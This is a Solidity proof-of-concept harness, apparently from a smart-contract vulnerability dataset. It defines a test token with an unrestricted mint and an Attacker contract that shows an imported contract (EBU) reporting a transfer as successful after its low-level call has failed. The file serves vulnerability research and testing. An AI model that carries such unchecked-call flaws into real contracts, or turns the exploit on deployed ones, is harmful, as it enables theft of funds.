pragma solidity ^0.4.24;

import "../dataset/unchecked_low_level_calls/0xa46edd6a9a93feec36576ee5048146870ea2c3ae.sol";

// A standard-ish ERC20 whose transferFrom REVERTS when allowance/balance
// is insufficient. Used both as the honest token and the "failing" token.
contract Token {
    mapping(address => uint) public balanceOf;
    mapping(address => mapping(address => uint)) public allowance;

    function mint(address to, uint amt) public {
        balanceOf[to] += amt;
    }

    function approve(address spender, uint amt) public returns (bool) {
        allowance[msg.sender][spender] = amt;
        return true;
    }

    function transferFrom(address from, address to, uint value) public returns (bool) {
        require(balanceOf[from] >= value);
        require(allowance[from][msg.sender] >= value);
        balanceOf[from] -= value;
        balanceOf[to] += value;
        allowance[from][msg.sender] -= value;
        return true;
    }
}

contract Attacker {
    EBU public ebu;
    bool public attackSucceeded;

    constructor(address _ebu) public {
        ebu = EBU(_ebu);
    }

    // Calls EBU.transfer even though the token.transferFrom will revert
    // (no allowance granted). In the vulnerable contract the failed
    // low-level call is swallowed and transfer() still returns true,
    // so a caller relying on that boolean is deceived.
    function attack(address token, address from) public {
        address[] memory tos = new address[](1);
        tos[0] = address(this);
        uint[] memory vs = new uint[](1);
        vs[0] = 1000;
        bool r = ebu.transfer(from, token, tos, vs);
        attackSucceeded = r;
    }
}
